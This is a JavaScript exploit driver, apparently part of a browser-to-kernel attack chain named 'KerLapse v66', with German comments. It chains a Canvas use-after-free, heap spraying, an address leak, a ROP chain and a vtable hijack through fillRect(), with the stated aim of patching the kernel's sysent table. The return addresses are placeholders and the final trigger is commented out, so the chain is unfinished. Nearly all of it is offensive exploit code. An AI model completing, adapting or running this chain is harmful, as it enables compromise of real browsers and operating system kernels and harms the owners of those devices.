window.runKerlapseV66 = async function() {
    let U = window.KerlapseUtils;
    let Prim = window.KerlapsePrimitive;
    let Addrof = window.KerlapseAddrof;
    let ROP = window.KerlapseRop;
    let OFF = window.KerlapseOffsets;

    U.logStage(0, 'OK', 'KerLapse v66 (desynchronized) gestartet.');

    try {
        // 1. UAF
        U.logStage(1, 'OK', 'Triggering Canvas UAF...');
        let uaf = await Prim.trigger();
        if (!uaf) throw new Error("UAF Trigger fehlgeschlagen.");

        // 2. Same-Type Spray (für den Reclaim-Test)
        U.logStage(2, 'OK', 'Spraying Same-Type Canvas2D Contexts...');
        let sprayCtx = Prim.spraySameType(300);
        
        // 3. Addrof (State Stack Realloc)
        U.logStage(3, 'OK', 'Versuche Address-Leak...');
        let leakSuccess = await Addrof.leakAddress(uaf.staleWrapper);
        
        // 4. ROP-Chain bauen
        U.logStage(4, 'OK', 'Baue ROP-Chain...');
        // PLATZHALTER: Am Wochenende durch echte User-RIP und User-RSP ersetzen
        let userRip = 0x0000000041414141n; 
        let userRsp = 0x0000000042424242n;
        let ropChain = ROP.buildChain(userRip, userRsp);

        // 5. ROP Spray
        U.logStage(5, 'OK', 'Sprayn von ROP-Objekten...');
        let spray = [];
        for (let i = 0; i < OFF.SPRAY_COUNT; i++) {
            let arr = new BigUint64Array(OFF.ARRAY_ELEMENTS);
            arr.set(ropChain);
            spray.push(arr);
        }

        // 6. Trigger
        U.logStage(6, 'WARN', 'TRIGGER: Rufe fillRect() auf (VTable Hijack)...');
        U.logStage(6, 'WARN', 'Erwarte: Schwarzer Bildschirm (Erfolg = Kernel Sysent gepatcht)');
        
        // Am Wochenende aktivieren:
        // uaf.staleWrapper.fillRect(0, 0, 10, 10);

        U.logStage(6, 'FAIL', 'SURVIVED: VTable Hijack noch nicht aktiviert.');

    } catch(e) {
        U.logStage('X', 'FAIL', 'FATAL: ' + e.message);
        throw e; // <--- WICHTIG: Fehler weiterwerfen, damit das UI rot wird!
    }
};
